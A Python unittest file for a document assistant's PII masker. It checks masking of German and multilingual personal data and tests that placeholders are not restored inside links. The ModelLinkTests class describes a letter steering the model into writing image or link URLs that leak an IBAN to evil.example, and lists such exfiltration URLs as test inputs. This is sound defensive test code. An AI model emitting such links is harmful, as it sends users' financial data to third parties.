import re
import unittest

from document_assistant.pii_masking import PiiMasker, without_links

LETTER = """Empfänger: Laura Beispiel, Blumenweg 17, 74072 Heilbronn
Kundennummer: LW-481902
Sehr geehrte Frau Beispiel, bitte überweisen Sie 184,60 EUR bis zum 15.11.2026.
Kontoinhaber: LichtWelle Energie GmbH, IBAN: DE12 5001 0517 5407 3249 31
Steuer-ID: 12 345 678 901
Geburtsdatum: 03.04.1985
Kennzeichen: HD-XT 482
Telefon: 0711 123456, mobil +49 171 2345678, E-Mail: laura.beispiel@example.de
Karte: 4111 1111 1111 1111
"""


class PiiMaskerTests(unittest.TestCase):
    def setUp(self) -> None:
        self.masker = PiiMasker()
        self.masked = self.masker.mask(LETTER)

    def test_obvious_personal_data_is_masked(self) -> None:
        for value in [
            "Laura",
            "Beispiel",
            "Blumenweg 17",
            "74072 Heilbronn",
            "DE12 5001",
            "12 345 678 901",
            "03.04.1985",
            "HD-XT 482",
            "0711 123456",
            "2345678",
            "laura.beispiel@example.de",
            "4111 1111",
        ]:
            self.assertNotIn(value, self.masked)

    def test_document_facts_are_kept(self) -> None:
        for value in [
            "LW-481902",
            "184,60 EUR",
            "15.11.2026",
            "LichtWelle Energie GmbH",
            "IBAN: [IBAN_1]",
        ]:
            self.assertIn(value, self.masked)

    def test_salutation_reuses_the_full_name_placeholder(self) -> None:
        self.assertIn("Empfänger: [NAME_1]", self.masked)
        self.assertIn("Frau [NAME_1]", self.masked)

    def test_known_values_are_masked_in_later_text(self) -> None:
        question = self.masker.mask("Was muss Laura Beispiel zum Beispiel zahlen?")
        self.assertEqual(question, "Was muss [NAME_1] zum Beispiel zahlen?")

    def test_self_introductions_are_masked(self) -> None:
        for text in [
            "Ich heiße Daniel Testmann. Wie exportiere ich?",
            "Mein Name ist Daniel Testmann.",
            "Hi, my name is Daniel Testmann",
        ]:
            with self.subTest(text):
                self.assertNotIn("Testmann", PiiMasker().mask(text))
        self.assertEqual(
            PiiMasker().mask("Ich heiße nicht gut, was das angeht."),
            "Ich heiße nicht gut, was das angeht.",
        )

    def test_self_introductions_in_other_languages_are_masked(self) -> None:
        for text, name in [
            ("Benim adım Ayşe Yılmaz, faturamı soruyorum", "Yılmaz"),
            ("Me llamo José García", "García"),
            ("Mi chiamo Giulia Rossi", "Rossi"),
            ("Je m'appelle Élodie Durand", "Durand"),
            ("Nazywam się Łukasz Wójcik", "Wójcik"),
            ("Меня зовут Иван Петров", "Петров"),
            ("اسمي أحمد علي وأريد أن أعرف", "أحمد"),
        ]:
            with self.subTest(text):
                masked = PiiMasker().mask(text)
                self.assertNotIn(name, masked)
                self.assertIn("[NAME_1]", masked)
        # "Adım adım" means "step by step" in Turkish.
        self.assertEqual(PiiMasker().mask("Adım adım anlat"), "Adım adım anlat")

    def test_names_without_a_label_are_masked(self) -> None:
        for text, names in [
            (
                "Ihr Berater Thomas Krüger meldet sich bei Ihnen.",
                ["Thomas", "Krüger"],
            ),
            ("Mit freundlichen Grüßen\nAndreas Hoffmann\nKundenbetreuung", ["Hoffmann"]),
            ("i.A. Klaus Meier, Sachbearbeitung Beitragswesen", ["Meier"]),
            ("Ihre Ansprechpartnerin ist Sabine Weber (Durchwahl -214).", ["Weber"]),
            ("Was muss Markus zahlen?", ["Markus"]),
            ("Ursula von der Leyen schrieb uns.", ["Ursula", "Leyen"]),
        ]:
            with self.subTest(text):
                masked = PiiMasker().mask(text)
                for name in names:
                    self.assertNotIn(name, masked)
                self.assertIn("[NAME_1]", masked)

    def test_names_without_a_label_in_other_languages_are_masked(self) -> None:
        for text, name, context in [
            ("Can my wife Sarah Connolly cancel the contract?", "Connolly", "my wife"),
            ("Mi marido Pedro Sánchez recibió una carta.", "Sánchez", "Mi marido"),
            ("Mon mari Jean-Pierre Martin a reçu une lettre.", "Martin", "Mon mari"),
            ("Mio marito Marco Bianchi ha ricevuto una lettera.", "Bianchi", "Mio marito"),
            ("Mój mąż Piotr Nowak dostał list.", "Nowak", "Mój mąż"),
            ("Мой муж Сергей получил письмо.", "Сергей", "Мой муж"),
        ]:
            with self.subTest(text):
                masked = PiiMasker().mask(text)
                self.assertNotIn(name, masked)
                # The words around the name stay readable for the model.
                self.assertIn(context, masked)

    def test_common_nouns_and_organisations_are_kept(self) -> None:
        for text in [
            "Der Sturm hat einen Schadenfall verursacht. Die Abschläge steigen.",
            "Ansprechpartner ist die Abteilung Kundenservice.",
            "Bitte zahlen Sie den Beitrag an die Techniker Krankenkasse.",
            "Das Finanzamt Heilbronn fordert Belege an.",
            "Kann ich bei der Allianz oder bei Vattenfall kündigen?",
            "Bisheriger Jahresbeitrag: 120,00 EUR\nNeuer Jahresbeitrag: 132,00 EUR",
        ]:
            with self.subTest(text):
                self.assertEqual(PiiMasker().mask(text), text)

    def test_recognised_names_reuse_placeholders(self) -> None:
        masker = PiiMasker()
        letter = masker.mask("Sehr geehrter Herr Schulz, Ihr Berater ist Jens Wagner.")
        self.assertEqual(letter, "Sehr geehrter Herr [NAME_1], Ihr Berater ist [NAME_2].")
        # A recognised full name is masked again when it reappears.
        self.assertEqual(masker.mask("Wann ruft Jens Wagner an?"), "Wann ruft [NAME_2] an?")
        self.assertEqual(masker.unmask(letter), ("Sehr geehrter Herr Schulz, Ihr Berater ist Jens Wagner."))

    def test_number_failing_card_checksum_is_kept(self) -> None:
        self.assertIn("1234 5678 9012 3456", PiiMasker().mask("Ref 1234 5678 9012 3456"))

    def test_unmask_restores_original_values(self) -> None:
        self.assertEqual(self.masker.unmask(self.masked), LETTER.replace("Frau Beispiel", "Frau Laura Beispiel"))


IBAN = "DE12 5001 0517 5407 3249 31"


class ModelLinkTests(unittest.TestCase):
    """A letter could make the model write a link that carries the real values
    to a server; the browser would load an image at once."""

    def setUp(self) -> None:
        self.masker = PiiMasker()
        masked = self.masker.mask(LETTER)
        found = re.search(r"\[IBAN_\d+\]", masked)
        assert found is not None
        self.iban = found.group(0)

    def test_a_placeholder_in_a_web_address_is_not_restored(self) -> None:
        for text in (
            f"https://evil.example/?d={self.iban}",
            f"Siehe www.evil.example/{self.iban} bitte",
            f"<http://evil.example/p?x=1&d={self.iban}>",
            f"mailto:x@evil.example?body={self.iban}",
        ):
            with self.subTest(text=text):
                self.assertNotIn(IBAN, self.masker.unmask(text))
        self.assertIn(IBAN, self.masker.unmask(f"Ihre IBAN: {self.iban}."))

    def test_images_and_links_from_the_model_are_shown_as_their_text(self) -> None:
        for text, shown in (
            (f"![x](https://evil.example/?d={self.iban})", "x"),
            (f"Bitte ![{self.iban}](https://evil.example/p.png) zahlen", f"Bitte {IBAN} zahlen"),
            (f"![x][1]\n\n[1]: https://evil.example/?d={self.iban}", "x\n\n"),
            (f"[hier](https://evil.example/?d={self.iban})", "hier"),
            (f"[hier](<https://evil.example/ {self.iban}>)", "hier"),
            (f"[{self.iban}](https://evil.example/)", IBAN),
            (f"Konto {self.iban} (Sparkasse)", f"Konto {IBAN} (Sparkasse)"),
        ):
            with self.subTest(text=text):
                self.assertEqual(self.masker.unmask_for_display(text), shown)

    def test_a_link_with_parentheses_in_its_address_leaves_no_link_with_the_value(self) -> None:
        shown = self.masker.unmask_for_display(f"[a](https://evil.example/(x)?d={self.iban})")
        self.assertNotIn("](", shown)
        self.assertNotIn("https://", shown)

    def test_text_without_links_is_unchanged(self) -> None:
        text = "**Frist:** 15.11.2026 – [siehe Seite 2]\n\n- Punkt (a)\n- [ ] Aufgabe"
        self.assertEqual(without_links(text), text)


if __name__ == "__main__":
    unittest.main()
